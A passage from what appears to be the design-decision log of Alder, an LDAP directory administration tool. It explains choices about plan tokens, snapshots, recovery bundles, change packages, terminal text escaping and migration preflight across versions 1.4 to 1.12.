  request sits with a short checks list, no failure, and nothing saying why.
  Branch protection does block the merge, so this was never a hole, but it cost
  two pull requests a round trip each. `mergeable.yml` runs on
  `pull_request_target`, which is scheduled from the base branch and therefore
  runs regardless, checks out nothing, and fails with the reason. It is not a
  required check: it reports a condition that already blocks the merge.

### 2026-09-13 — the plan becomes the operation

- **The plan is the source of the operations, and apply may not reconstruct
  them.** 1.4's baseline bound the state a change depended on and nothing about
  the change, so a client could plan one modification and apply another against
  the same attributes and be told the plan was current. The baseline is now two
  MACs: one over the exact operation — type, DN, every modification in order,
  every value — and one over the state. The apply recomputes both from what it
  was sent and what it reads. Rejected: storing plans server-side and applying by
  plan id. That is persistence, which v1 does not have, and it would make a
  restart lose every reviewed plan instead of merely invalidating its tokens.
- **Mismatch and staleness are different answers.** A request that is not the
  planned operation is the client's mistake and gets `400 plan_mismatch`; a
  planned operation the directory has moved away from is nobody's mistake and
  gets `409`. A token that verifies neither way is reported stale, because the
  honest remedy for both is the same: plan again and look.
- **Stale stays `error: conflict`, with `cause: plan_stale` added.** The first
  cut changed the code to `plan_stale`; the 1.4 HTTP test pinning `conflict`
  failed, which is what it was for. Error identifiers are API.
- **Never replan and apply on the caller's behalf.** The interface disables Apply
  on a stale plan and offers Recompute plan, and applying is possible again only
  once the new plan has been rendered. Rejected: an automatic retry with a fresh
  plan when nothing in the new plan "looks different" — deciding that is the
  operator's review, done by the program.
- **LDIF is read in a mode the caller names, and a mixed document is refused.**
  `changes` makes every record the operation it states; `desired` makes every
  record a statement of state and accepts no `changetype`. Rejected: inferring
  the mode per record, which is exactly the silent reinterpretation a desired-
  state input must not do — a `changetype: add` that became a modification is
  a different change from the one written. That was 1.4's import behaviour with
  reconcile on, and it is fixed: only records with no `changetype` reconcile.
- **Absence never means deletion,** in any mode, and no flag is offered to make
  it. A document that omits an entry is not a document about that entry.
- **Schema validation judges only what the schema states and the operation
  would produce.** An undefined class or attribute, an attribute no class
  permits, a second value in a single-valued attribute, a missing required
  attribute on an add. Anything that depends on server behaviour is left for the
  server: the RDN attribute counts as present, operational attributes are exempt
  from class permission, and when no object class is visible the class rules are
  skipped entirely. A false `invalid` withholds a change the directory would have
  accepted, which is worse than letting the directory refuse it.
- **Impact is facts, not a risk score.** Target kind from the locations the
  server announces; membership gained and removed by replaying modifications
  over the live values; inbound references and how many the plan would leave
  dangling; deletions grouped into subtrees. A score would be a claim about the
  operator's directory that Alder cannot back.
- **Reference search runs as the session's bind and says so.** Entries the ACLs
  hide are indistinguishable from entries that do not exist, and no LDAP
  operation reports the difference. Above 2,000 deleted or renamed entries the
  search is not run at all and the plan says it was not analysed, rather than
  reporting a partial count as if it were the answer.
- **Sensitive values are bound by shape and withheld everywhere a change is
  rendered.** A token binds a `userPassword` modification by name, operation
  and count — the rule `set_password` always had — so no token is a function of
  a password. Plan records carry `{size}` instead of the value, previews
  `withheld (n bytes)`. Doing this found a real leak: `/changes/apply` and the
  change preview echoed a directly-set `userPassword` back to the browser. A
  size-only value is refused on the way in rather than written as empty.
- **A latent 1.4 bug, found by the design rather than by a test.** Verifying a
  reconciled plan read back only the attributes of the narrower modification,
  while its token covered every attribute the document named, so a reconciled
  plan looked stale against any real server. The fake directory returned whole
  entries and hid it. Verification now reads the token's attributes too, and a
  test uses a fake that returns only what it is asked for; the conformance suite
  applies a reconciled desired-state plan on both servers.
- **The equivalence invariant is a test of executed operations, not end state.**
  It plans a mixed set over HTTP, applies it as a client would, and compares the
  recording session's operations one for one and in order with the plan's
  records, using a comparison written in the test rather than the production
  token. Three deliberate breaks — an inverted `deleteOldRDN` on the apply side,
  reordered modifications on the apply side, an inverted `deleteOldRDN` in the
  plan's rendering — each fail it.
- **Membership impact had to be made cheap before it could ship.** As first
  written it keyed every member as a parsed DN on both sides, three times over:
  planning an add of 100 members to a 100,000-member group went from 25 ms to
  about a second. A byte-equal pre-pass, recognising an append positionally,
  and a scan that keys plain DNs without parsing (held to the parser's answer
  by a test) bring it to roughly 75–110 ms and 33 MB; framing token fields
  without `fmt` took classification alone to 34 ms for the add and 24 ms for a
  replace, against 25 and 38 in 1.4.

### 2026-09-13 — one plan for every write

- **A single change is a plan of one.** The confirmation dialog that every
  single write in the interface goes through -- entry edits, creation, rename
  and move, deletion, passwords, memberships, schema definitions, configuration
  settings, and each record applied from the import panel -- now plans the
  change with `POST /plan` and applies it to `POST /changes/apply` with the
  plan's token. Rejected: a separate single-entry planner, or a dedicated
  "plan one change" endpoint. The planner already takes a list; a second
  representation of "what will happen" is exactly what 1.5 set out to remove.
- **Preview is something a plan contains, not a second model.** The dialog shows
  the LDIF and Ansible rendered inside the plan item. `POST /changes/preview`,
  which renders without reading the directory, is kept and marked deprecated
  rather than removed: it is a documented 1.x endpoint, and deleting it buys
  nothing the interface still needs. It is no longer called by the interface.
- **The dialog applies the change it reviewed, not the plan's record.** A single
  change is always planned as exactly itself, so the two describe one operation
  -- and only the staged copy still holds a password or a withheld sensitive
  value. The token holds the server to that equivalence.
- **A plan under review is never replaced silently.** The dialog's plan query
  does not refetch on focus or reconnect and is discarded when the dialog closes.
  A refused apply leaves the dialog showing the refusal with Apply disabled; the
  operator asks for a new plan, sees it, and only then can apply.
- **Nothing to do offers nothing to do.** An `unchanged` plan disables both Apply
  and staging. A `conflict` or `invalid` plan is shown and not offered for
  applying, but can still be staged, because a later change in a set may be what
  makes it apply.
- **Secrets are bound by a session-scoped keyed MAC.** 1.5 bound a password
  change by its type and DN and a sensitive value by its count, so a different
  password of the same length verified. The operation MAC now includes an HMAC
  of each secret under a key derived from the process's random fingerprint key
  and the session ID. Rejected: an unkeyed digest (SHA-256 of a password in a
  token is an offline guessing oracle); a stable server secret (a new
  configuration value to generate, protect and rotate, for a guarantee the
  per-process key already gives); binding under the process key alone (any
  session on the server could then test guesses by planning them and comparing
  tokens). The cost is that a token carrying a secret only verifies in the
  session that planned it. The state half still binds stored secrets by count.
- **Configuration is where the server keeps it, announced or found.** 389 DS
  announces no `configContext`, so its `cn=config` was being classified as data.
  A change is `config` if it is under the announced context or under the
  configuration tree Alder found answering at connect time -- both locations the
  server itself established, neither a guess from the DN's spelling.
- **The equivalence proof covers every family the dialog builds.** Create,
  multi-attribute modify, rename, move, delete, a schema write, a configuration
  write and a password are each planned and applied over HTTP and compared
  operation for operation with what the plan showed. Eight deliberate breaks
  on the apply path -- one or more per family -- each fail it.

### 2026-09-13 — snapshots, comparisons, and the one write path

- **A snapshot is its own format, not LDIF.** It has to say things LDIF cannot:
  that a value was withheld and how many there were, what was excluded, what
  the schema said about each attribute, whether the capture was whole, and
  where it came from. Written into LDIF, those would be comments nothing reads
  back, and an LDIF content record is also something the import panel would
  happily apply. A JSON document with `format`, `version` and `kind` cannot be
  mistaken for a change. LDIF export is unchanged and remains the format for
  moving entries.
- **Canonical, and checksummed without the time.** Entries parent-first, attributes
  `objectClass`-first then by name, values by their matching-rule key. SHA-256
  over everything but `createdAt`, so an unchanged directory produces the same
  checksum twice. A change to the captured content or the covered metadata
  invalidates it; a change to `createdAt` does not, by design. It is an integrity
  check against corruption, described everywhere as neither authentication nor
  a signature. Rejected: signing, which needs a key to
  manage and would suggest an authenticity nobody can check.
- **Sensitive attributes are a count, never a digest.** A hash of a password in
  a file people share is an offline guessing oracle. The consequence, stated in
  the documentation: a password changed to another password is invisible to a
  comparison, and a restore from a snapshot never writes one.
- **Never partial.** A size limit, a referral or more than 50,000 entries makes
  capture fail with `snapshot_too_large`. `completeness` exists as a field with a
  single value, so a future partial kind would be a new value an old reader
  refuses, not a document it misreads.
- **Unknown fields are refused.** A 1.x reader that skipped a field a later
  writer relied on would compare wrongly without saying so. Snapshot format
  version 1 was introduced in 1.7, and every later 1.x release will continue to
  read it.
- **Direction is explicit, and only a live source proposes changes.** `added` means
  in the target and not in the source, always. Candidates exist only when the
  source is the directory, because that is the only side a change can be made
  to, and they move it toward the target. Rejected: proposing changes for two
  snapshots "to apply somewhere", which is a plan without a directory to plan
  against.
- **A candidate is a list of change requests, and nothing more.** The interface
  stages the selected ones into the changeset, which plans them against the
  directory as it is then. There is no "apply this diff" endpoint. The mapping
  is proven the way 1.6's dialog was: capture, drift, compare, select everything
  including an explicit delete, plan, apply, compare again, and find nothing.
  Four deliberate breaks of the mapping each fail it: removed values not
  deleted, an attribute dropped from an add, an absent attribute not deleted, a
  delete not produced.
- **Deletion is never inferred.** A partial comparison produces no delete at all
  (`incomplete_comparison`). A complete one produces deletes marked
  `destructive`, which "select all" skips and which each need their own
  checkbox. "Could not read" is `unknown` and never `removed`: a truncated live
  read, a scope that differs, or an attribute the live directory says the bind
  DN cannot read. Checking access costs one request per attribute, capped at 500
  per comparison, after which the rest are `access_not_verified`.
- **Renames only by a shared identity.** `entryUUID` or `nsUniqueId`, recorded as
  the entry's `id`. Rejected: matching entries by similar attributes. A wrong
  guess turns into a `modrdn` of the wrong entry.
- **Equality follows the matching rule, conservatively.** A rule Alder implements,
  named the same on both sides, decides equality. Anything else compares bytes
  and is listed as such. Byte comparison can over-report a difference; it
  cannot hide one.
- **Cross-vendor means the announced vendors differ, including one that announces
  none.** OpenLDAP announces no vendor, so a rule requiring both to be named would
  never have fired for the pairing the harness exists to test.
- **Data only.** A base in the schema or configuration tree is refused with
  `snapshot_scope_unsupported`. Their identity and value ordering are different
  problems, and 1.7 does not pretend to solve them.
- **The request limit stays at 16 MB.** Measured: 10,000 people and a group of all
  of them come to 5.0 MB compact (12.4 MB indented). That covers a comparison of
  one ~30,000-entry snapshot with the directory or two ~15,000-entry snapshots.
  Raising the limit globally would raise it for every endpoint. Instead the
  interface measures what it would send and refuses with the reason, and a
  larger capture can still be downloaded. Build, decode and diff each grow
  about 12× from 1,000 to 10,000 entries (0.20 s, 0.40 s and 0.31 s at 10,000),
  so none of them is quadratic in entries or in group size.
- **Stateless, still.** Snapshots are downloaded and uploaded. The server keeps
  no copy, no history and no schedule.

### 2026-09-14 — the command line is a client

- **Subcommands of `alder`, not a second binary.** The root command took no flags
  and ran nothing, so `alder snapshot`, `diff`, `plan`, `apply` and `version` sit
  beside `alder serve` without changing a single existing invocation, flag or
  `ALDER_*` variable, and the container still starts `serve` by default. Rejected:
  `alderctl`, which would double every release archive and SBOM to avoid a
  compatibility problem that does not exist.
- **This reverses a stated position, deliberately.** `cmd/alder` said there was
  "deliberately nothing else" because a second interface to the same operations
  is a liability. The condition under which the client exists is that it is not
  one: it implements none of the operations. The package comment now says that
  instead.
- **A client of the HTTP API, not an in-process engine.** The commands talk to a
  running Alder through a Go client generated from `api/openapi.yaml`, beside the
  server interface and models. Rejected: linking the planner and driver into the
  command, which would mean a second place that holds credentials, opens LDAP
  connections and issues plan tokens -- under a different per-process key, so its
  plans would bind secrets and state differently from the server's. One Alder
  process issues and checks tokens; the web interface and the command line both
  ask it.
- **JSON is the server's bytes.** `diff --json` and `plan --json` are the API's
  response as it came, and a snapshot is sent to `/diff` as the file's own bytes.
  Re-encoding either would drop fields the client's generated types do not know:
  on the way out that loses information, and on the way in it would hide exactly
  the unknown field a version 1 snapshot reader must refuse. The client checks
  only that a file is one JSON object, so a crafted file cannot close the
  request's object and write the other side of the comparison itself.
- **Exit codes are a small stable table.** 0 done or no differences, 1 differences,
  2 incomplete (winning over 1), 3 not applicable as written, 4 the plan no longer
  holds (`plan_stale` or `plan_mismatch`), 5 not confirmed, 6 stopped partway,
  7 usage (a malformed input among it, since 2026-12-28), 8 anything else. Differences are not a failure, and a partial
  comparison is never reported as "no differences".
- **Apply always plans, and applies that plan.** What is sent is the web
  interface's rule from `web/src/lib/plan.ts`, ported and tested case for case: an
  exact change from the client's own copy (for LDIF, the document as the server
  parses it), a desired-state change from the plan's record, each with the plan's
  baseline. A stale or mismatched plan stops with nothing written and is never
  planned again and applied. A plan with a conflict or an invalid item is not
  applied at all -- stricter than the changeset view, which can apply the
  applicable subset, because a script should not quietly do part of what it was
  asked.
- **Confirmation is explicit.** At a terminal the answer defaults to no. With no
  terminal to ask -- a pipe, CI, input on standard input -- `--yes` is required,
  and the command refuses before connecting. `--yes` answers the question and
  nothing else. A plan with deletions also needs `--allow-deletes` when `--yes`
  answers.
- **No secret is a flag.** Passwords come from `ALDER_BIND_PASSWORD`, a file, or
  standard input; an empty one is refused rather than becoming an anonymous bind.
  There is no hidden interactive prompt: it needs `golang.org/x/term` as a direct
  dependency, and dependencies are not added without asking.
- **The environment fills in connection flags, never safety flags.**
  `internal/envflags` is `alder serve`'s mechanism, moved so both can use it, with
  an annotation that keeps a flag command-line only. `--yes`, `--allow-deletes`,
  `--force`, `--insecure-skip-verify`, `--bind-password-stdin`, and the flags
  choosing what is operated on do not read variables.
- **Streams and files are predictable.** `-` is standard input (or output for
  `snapshot --output`), standard input has one owner, standard output carries only
  the data asked for, and everything for a person goes to standard error. Files
  are written to a temporary name, synced, checked when they are snapshots, and
  then named with a hard link that fails if the name exists -- or replaced by
  rename with `--force`.
- **Directory text is escaped for terminals.** Control characters and
  bidirectional overrides in values, DNs and messages are printed as escapes. No
  colour at all, so no rules about when it is safe.
- **Deletions from a comparison need two explicit acts.** `diff --stage-deletion`
  selects one by DN (never `--stage`, never a wildcard), and `apply --yes` needs
  `--allow-deletes` to send it. Only change requests the server derived are
  written; the client derives nothing.
- **Tested at two layers, and broken on purpose.** A stub Alder holds the client to
  its contract -- streams, codes, files, confirmation, what is sent back. The
  conformance suite runs the real server against both directories for the whole
  snapshot, diff, plan and apply workflow, and asks the client and the API the
  same questions: the snapshot matches apart from `createdAt`, the comparison
  matches exactly, and the plan matches apart from its session-bound baselines.
  Six deliberate breaks of the client each fail a test. The client's tests also
  run on Windows in CI.

### 2026-09-14 — comparing two snapshots needs no directory

- **`POST /diff` asks for a session only when a side is live.** The handler
  decodes the request's shape, and calls the session check only if either side
  is `live` -- before either snapshot is read, so an unauthenticated live
  comparison is refused as unauthorised and never parses a snapshot. Two
  snapshots go through the same decoding and the same `diff.Compare`, with no
  attribute-access probe, because there is no directory to ask. Rejected: a
  second handler or endpoint for snapshots, which would be a second place for
  the comparison to drift from.
- **A sessionless comparison is still bounded untrusted input.** It stays under
  the `/api/v1` in-flight gate, `alder serve`'s 16 MB body limit and the request
  timeout, and its snapshots are decoded as strictly: malformed JSON, unknown
  fields, a checksum mismatch, an unsupported version, and more than 50,000
  entries are all refused. No new route, no new limit, no new exception.
- **The client sends nothing it does not need.** `alder diff a.json b.json` checks
  only `--api-url`, opens no session, and reads no password. Directory flags
  inherited from the environment are ignored rather than refused. A server
  before 1.8 answers such a request with `401`; with directory flags present the
  client makes the comparison again with a session, and without them it says
  what to add.
- **Proven with a directory that cannot be reached.** The API tests run the server
  with a driver that counts connection attempts and connects to nothing, and no
  session in its store. Two snapshots compare with zero attempts and no cookie
  issued, and the answer is byte-identical to the same request made with a
  session. A live side without a session is `401`, also with zero attempts. The
  client's test does the same end to end against the real server and its real
  LDAP driver with no directory anywhere, and a deliberate break -- asking for a
  session before decoding -- fails it.
- **The command line's equivalence with the web interface is stated precisely.**
  It uses the same server-side Snapshot, Diff, Plan and Apply. It adds a
  client-side safety policy: confirmation, `--allow-deletes`, and refusing a plan
  that already holds a conflict, where the changeset view can apply the
  applicable part. The policy decides whether a request is sent; what is sent
  goes to the same endpoint with the same plan tokens.

### 2026-09-14 — recovery bundles (1.9)

- **Recovery is compensation, derived before an apply and handed over after.**
  A bundle holds the compensating changes Alder can derive from each entry as
  it was read immediately before its change, only for the changes that applied,
  to run in reverse order. It is not a transaction, a rollback, a backup or a
  restore, and the documentation never calls it one.
- **There is no second write path.** `POST /recovery/inspect` validates a bundle
  and returns ordinary change requests. Those are planned, reviewed and applied
  through `/plan` and `/changeset/apply` like any other change.
  - Rejected: an endpoint that applies a bundle, and any server-side storage of
    bundles. The server keeps nothing.
- **Drift is a general precondition, not a recovery feature.** `ChangeRequest`
  gained `expect`: attributes that must hold exactly these values, optionally
  nothing else.
  - The planner reports a change whose entry does not hold it as `conflict` with
    `expected_state_differs`.
  - Its attribute names are folded into the baseline, and it is checked again at
    apply, because a token cannot see an attribute added after planning.
  - A change with `expect` and no baseline is refused.

  Rejected: a recovery-specific planner, and relying on the token alone.
- **An expectation is the whole after-state of each touched attribute.** Values
  are compared by the attribute's equality rule. A compensating delete
  expects the entry's user attributes exhaustively, not counting
  `objectClass`, operational, identity or sensitive ones.
  - This is what makes a later change to any value visible as drift, rather
    than a compensation that quietly succeeds around it.
  - The cost is size. A modification of a 5,000-member group carries 5,000
    values: a 270 KB bundle, and an in-process apply of 15 ms instead of 1.6 ms.
  - Rejected for now: expecting only the touched values, which would hide
    drift in the rest; and a digest form, which would be a second wire shape.
- **The pre-state comes from the plan check's read where that is safe.**
  - With recovery asked for, the verification read is widened to what recovery
    needs, and reused.
  - The entry is read again once a change other than a modification has run.
    Adds, deletes and renames are what servers answer with changes elsewhere,
    such as referential integrity.
  - It is also read again when an earlier change in the request touched the
    entry or one above it.

  Measured in-process:
  - 1 modification: 1 read either way, 69 µs to 103 µs;
  - 100 modifications: 100 reads either way, 2.5 ms to 5.1 ms.

  A stale read cannot write the wrong thing: its expectation fails and the
  plan reports drift.
- **Compensations of one entry are merged when a bundle becomes changes.** A
  plan reads every change against the directory as it is. Two compensating
  modifications of one entry would otherwise plan as one that applies and one
  that reports false drift.
  - Modifications of one entry within a run of modifications become one, their
    mods in execution order.
  - A modification followed by the delete of that entry becomes the delete.

  Still in rounds, and documented: a parent and child both added (the parent
  is `has_children` until the child is gone), and an entry deleted and added
  again.
- **The operation matrix.**
  - Attribute modifications are exact.
  - An add is compensated by a guarded delete, never a subtree delete, and is
    exact.
  - A delete is always partial: a new identity, unreadable attributes unknown,
    sensitive values not restored.
  - A rename or move is compensated by a rename back, and is exact.
  - A password change is unavailable.
  - A sensitive or server-owned attribute in a modification makes it partial.
  - Schema and configuration are unavailable in 1.9.
- **The format is its own.** It is `alder-recovery` version 1: not a snapshot,
  not LDIF, not a plan.
  - It is decoded strictly: unknown fields, trailing content, a sensitive
    attribute with values, a password change as a compensation, inconsistent
    recoverability and more than 2,000 steps are all refused.
  - The checksum covers everything but `createdAt` and `checksum`, and detects
    corruption only.
  - Recovery format version 1 was introduced in Alder 1.9, and later 1.x
    releases will continue to read it.
- **The origin is announced, not proven.** A bundle records vendor, vendor
  version and naming contexts, and no host, port or bind DN. When they differ
  from the session's, the interface asks for confirmation before staging, and
  `alder apply --recovery` needs `--allow-origin-mismatch`.
- **The response carries the bundle as the recovery package encoded it.** The
  result field is `json.RawMessage` in Go (`x-go-type`), and TypeScript keeps
  the full schema. Rejected: passing the bundle through the generated types,
  which re-encoded it and cost a third of the time on a large bundle.
- **Command line.**
  - `apply --recovery-out FILE` writes the bundle only after reading it back and
    verifying it, with mode 0600, never over an existing file without
    `--force`, and never to `-`.
  - A partial apply writes it and keeps exit 6. Nothing applied writes nothing.
  - `plan` and `apply` take `--recovery FILE` as a third input and send the file
    unchanged.
  - None of these flags reads the environment.
- **Interface.**
  - Preparing a bundle is opt-in per apply.
  - The change dialog stays open after applying so the bundle can be
    downloaded, and holds `onApplied` back until it closes.
  - The Changeset view loads a bundle into a preview: the applied changes and
    their limitations, the origin, the compensations and their drift.
    "Review plan" stages them into an empty changeset and checks them, and
    Apply stays disabled until a plan is shown.
- **Proven by breaking it.** HTTP tests take a changing in-memory directory
  from S0 through apply, inspect, plan and apply, and back to S0. Seven
  deliberate breaks each fail tests:
  - a forgotten removed value;
  - the wrong RDN;
  - forward order;
  - a compensation for a failed change;
  - an attribute restored that S0 lacked;
  - derivation from the post-apply state;
  - a password in a recreated entry.

  The same round trips run against OpenLDAP and 389 DS.

### 2026-09-14 — 1.9 finalisation: what exact means, and directory text on screen

- **`exact` is about ordinary directory data, and now says so everywhere.**
  Exact recovery means Alder can derive compensating changes that restore the
  ordinary directory state it captured before the change: the user attributes a
  modification touched, an added entry's absence, a renamed entry's former name
  and parent. All of it is subject to the plan's drift checks. It never meant
  byte-identical server state, and RECOVERY.md, PLAN.md, the README and the API
  description now list what is outside it: operational attributes such as
  `modifyTimestamp` and `createTimestamp`, server-generated identifiers such as
  `entryUUID` and `nsUniqueId`, replication metadata, and attributes the bind
  could not read. The model is unchanged: modify, add and rename are exact,
  delete is partial, password and schema or configuration changes are
  unavailable.
- **One display rule for directory strings, in one helper.** The recovery
  proof showed an entry whose RDN held U+202E rendering reordered in the tree,
  though the recovery preview and the command line escaped it. The recovery
  helper moved to `web/src/lib/display.ts` as `safeText`, and every place the
  interface renders an LDAP-controlled string calls it: the tree, the entry
  header and dialogs, values, the search table, members, references,
  membership, plans and changesets, comparisons and snapshots, the overview and
  monitor, the schema browser, imports, error messages and the LDIF and Ansible
  preview.
  - **The set.** C0 controls except tab and line feed; DEL; C1 controls; LRM,
    RLM and ALM; the embeddings, overrides and isolates U+202A–U+202E and
    U+2066–U+2069.
  - **Why tab and line feed stay.** They lay text out and cannot reorder it, so
    multi-line values keep their lines.
  - **The command line.** It gained the three marks, so both escape the same
    set, and it still escapes tab and line feed, which a terminal cannot show
    otherwise.
- **Escaped where rendered, never where kept.** `displayText` still returns the
  value itself, because membership removal and table sorting use it. The
  helper is applied in JSX and tooltips only, so navigation, copy buttons,
  keys and API requests carry the original string.
  - Rejected: escaping in `displayText` or `rdnOf`, which would have sent
    escaped text to the directory.
  - Rejected: a CSS isolation rule, which cannot neutralise an explicit
    override inside the text.

### 2026-09-14 — 1.10: schema snapshots and schema comparison

- **A new kind in format version 1, not a version 2.** COMPATIBILITY.md already
  allowed a later 1.x to add "a new kind", and a schema is a different document
  rather than a new shape of the data one. `kind: schema` has its own strict
  field set; the data reader refuses it by kind and the schema reader refuses a
  data snapshot the same way. A release before 1.10 refuses it as
  `snapshot_invalid`, which is the promised behaviour for a kind it does not
  know.
- **The OID is the identity; names are aliases.** A renamed definition is a
  modification of `names`. A NAME claimed by two OIDs makes both `unknown`
  (`ambiguous_name`). Descriptor-style OIDs, which 389 DS publishes for a few
  definitions, are compared by exact text and flagged `non_numeric_oid`, never
  acted on.
  - Rejected: pairing by NAME when OIDs differ. It is the fuzzy identity the
    product refuses everywhere else.
- **Each definition is stored twice, parsed and as text, and the two must
  agree.** The comparison reads fields; people read text. Decoding re-parses
  every definition and refuses a document whose fields and text disagree, so an
  edited field cannot pass as the published definition.
- **Semantics versus metadata.** Every field that changes what a definition
  does is `core`; `DESC` is its own category and still a modification; `X-`
  extensions alone make `metadata_only`, which is reported and never proposed.
  `X-ORIGIN` and `X-SCHEMA-FILE` are left out of what Alder writes; the server
  records its own.
- **What is actionable is what the server states.** Configuration collections,
  read fresh at comparison time, say which collection holds a definition;
  `X-ORIGIN 'user defined'` says a directly writable subschema's definition was
  added by an administrator. Anything else is `server_defined`. An addition
  needs a target, chosen explicitly where there are several.
  - Rejected: classifying "custom" by OID arc or by name prefix. `origin`
    unknown is better than a confident wrong answer.
  - The collection map is read at comparison time rather than taken from
    connect time, so a definition added in the same session can be changed
    again without reconnecting.
- **Order is computed once, on the server, and returned.** `order` is a
  topological order (dependencies before dependents, referrers before a removed
  definition, removals last), ties broken by element kind then OID. The
  interface and the command line stage in it; a selection missing a dependency
  is refused with `dependency_required`, never completed automatically. A cycle
  gets no order and no change.
- **The plan checks schema sets in order too.** A post-pass over a computed
  plan reads schema-entry changes in sequence against the live schema and turns
  a definition named before it exists, or removed while still named, into a
  conflict. It is the same check whether the set came from a comparison or was
  written by hand.
- **Usage is never assumed to be zero.** A removal's impact is
  `used_by_entries` only on positive evidence from a one-entry search;
  otherwise `usage_unknown`. At most 50 searches run per comparison.
- **A live schema capture reads the schema fresh.** The session cached the
  parsed schema and invalidated it only after its own writes, so a comparison
  with the live schema would have missed a change made elsewhere. `Session`
  gained `RefreshSchema`; data captures keep using the cache.
- **No new command family or endpoint.** `kind` on the capture request and on a
  live diff side; a live side without one takes the other side's kind; mixed
  kinds are refused. `alder snapshot --kind schema`, `alder diff`, stage by
  OID. The data-shaped `counts` stay filled, with `metadata_only` counted as
  `unchanged`, so an older client's exit status still means "core differences".
- **`dITStructureRules` are not captured.** They are identified by integer rule
  IDs rather than OIDs, the parser does not read them, and the document says so
  in `coverage.notCaptured` rather than omitting them silently.
- **Proof.** Conformance on both servers: capture twice with identical content,
  zero differences against live, an attribute type and a dependent class added
  and compared, refused out of order, planned and applied in order, modified,
  removed in reverse order, zero differences after each. Cross-server: the
  harness schema, installed identically on OpenLDAP and 389 DS, has zero core
  differences, and one deliberate `SINGLE-VALUE` change makes exactly one. Seven
  deliberate breaks — identity by NAME, a forgotten `MUST`, `SYNTAX` treated as
  equal, a class ordered before its attribute type, an unselected deletion
  included (command line and interface), `SINGLE-VALUE` normalised away — each
  fail the tests.

### 2026-09-16 — 1.11: change packages, and what may not travel

- **A package is intent; a plan is what one directory would do about it now.**
  The package holds the changes an operator means to make. Every target
  validates it against its own state and makes its own plan. There is no path
  from a package to an apply that skips the plan, in the interface, on the
  command line or in the API, and there is deliberately no `alder package
  apply`: `plan --package` and `apply --package` are inputs to the commands that
  already show a plan.
- **Plan tokens never appear in a package.** A baseline is a MAC under a key
  that exists only in one server process, scoped to a session; it is
  uncheckable anywhere else, so carrying one could only ever be theatre.
  `expect` is left out for the same reason in reverse: it describes the source
  environment's current values, and promoting it would refuse every target that
  legitimately differs. The strict reader refuses both fields along with every
  other it does not know, so neither can be smuggled in.
- **Schema changes travel as intent, not as modifications.** Installing an
  attribute type is a modify of `attributeTypes` on `cn=schema` on 389 DS and of
  `olcAttributeTypes` on a configuration collection on OpenLDAP. A package
  records the element, the operation, the OID and the definition; each target
  builds its own modification through the existing schema write path. The
  conformance proof shows one package becoming a change to
  `cn={4}alder,cn=schema,cn=config` on one server and to `cn=schema` on the
  other.
  - Rejected: packaging the modification and rewriting it on arrival. That is a
    provider transformation, which this milestone does not have and 1.x may
    never want.
- **Promotion is revalidation, never replay.** The same bytes go to each
  environment. Test accepting a package says nothing about production: an entry
  that differs is a conflict there, not an overwrite, and one that already holds
  what the package describes is `already_satisfied` rather than a failure.
  Neither outcome changes the package.
- **An add whose entry already matches is satisfied intent.** The first
  conformance run reported it as a conflict, which is right for a plan and wrong
  for a promoted change somebody applied here last week. It is
  `already_satisfied` when the entry holds everything the item describes, and a
  conflict only when it is there and different.
- **Dependencies are explicit, and derived once.** Array order carries no
  meaning. Alder works the graph out from the changes when a package is built --
  a class after the attribute types it names, an entry after its class and its
  parent, a child's deletion before its parent's -- and writes it into the
  document, where it can be edited. A graph with a missing identifier, a
  self-dependency or a cycle is refused rather than silently repaired.
- **Secrets are forbidden, and omissions are recorded.** A password change
  cannot be packaged: it is refused when the package is built and listed in
  `omitted` with a machine-readable reason, so nothing is dropped silently. A
  change naming a sensitive attribute is refused outright, including one written
  into a document by hand. No escrow, no placeholder, no claim that packages can
  promote provisioning that involves a password.
- **Recovery belongs to the apply, not to the intent.** A bundle is derived from
  the entries as they were in that directory immediately before the change, so
  the same package applied to two directories produces two different bundles --
  proved against both servers. Packages never contain bundles.
- **Validation is separate from the plan, and is not kept.** It answers "can
  this be interpreted here", prepares ordinary change requests for what is
  ready, and stops. It is never persisted as a reusable plan, and the statuses
  are machine-readable: ready, already_satisfied, no_op, conflict,
  dependency_missing, unsupported, target_incompatible, unknown.
- **Reading a package needs no directory.** `POST /packages/inspect` and
  `alder package inspect` check format, graph, definitions, secrets and checksum
  with no session, which is what a pipeline can run before it has credentials.
  Target compatibility still needs a target.
- **Identity is provenance, not authority.** A package carries a generated UUID,
  independent of the filename, and it is part of what the checksum covers. It
  grants nothing, and Alder keeps no record of it: no catalogue, no deployment
  history, no environment registry. The artifact is the operator's.
- **No DN translation in 1.11.** Promoting between `dc=dev,dc=example,dc=com`
  and `dc=example,dc=com` is a real need and a real hazard: an implicit rewrite
  that caught some references and not others would be a silent corruption, and
  an explicit one needs a preview and a model for every reference -- members,
  superiors, DN-syntax attribute values. It is left out deliberately, and a
  package is portable only where the DNs are.
- **Portability is reported, never transformed.** A change that cannot travel is
  omitted with a reason; a target that cannot perform one says `unsupported`.
  There is no OpenLDAP-to-389 DS rewriting, and no provider abstraction: that
  milestone can start from a clean statement of what is portable rather than
  from a half-built engine.
- **A plan follows the schema through the set.** Packages made schema-first sets
  ordinary: install a definition, then add the entry that uses it. Judging every
  change against the schema as it is now refused the entry the directory would
  have accepted, which is the one failure mode schema validation must not have.
  The planner now carries a view of the schema as the set would leave it and
  judges each change against that view. Only a change that would actually run
  updates the view, so the dependency check moved into the same walk: a schema
  change refused for its dependencies adds and removes nothing, and the changes
  after it still see the schema they were written against.

## 2026-09-17 — 1.12: migration preflight, and what it will not do

- **Preflight is read-only analysis.** It reads the target, never writes, never
  changes the artifact, and produces nothing a plan or an apply reads. The
  session reaches it as a type without Apply, the HTTP tests drive every mode
  against a directory that records writes, and the conformance suite compares
  both servers' data and schema before and after.
- **One artifact, one live target.** The source is client-held -- a change
  package, a schema snapshot or a data snapshot -- and the target is the session's
  directory. Alder does not connect to two directories at once.
- **Package validation is reused, not duplicated.** A package preflight runs
  validation first and carries each item's status on its findings; what
  preflight adds is what validation does not ask.
- **Compatibility is semantic, not vendor-name based.** Definitions are compared
  by OID and meaning through the schema comparison; syntaxes and matching rules
  by what the target publishes; `crossVendor` is metadata and decides no finding.
  Which snapshot definitions a server supplied itself is read from what the
  snapshot recorded -- collections, or `X-ORIGIN 'user defined'` -- never from the
  vendor.
- **Unknown visibility never becomes absence.** An entry the server admits
  exists and the bind cannot read is unknown. Where a server conceals an entry
  exactly as a missing one, nothing can tell them apart, and the finding says it
  is the server's account to this bind. Unknown keeps a report from being
  compatible. The presence probe compares `cn`, not `objectClass`: OpenLDAP
  refuses a compare of an OID-syntax attribute with a non-OID value before it
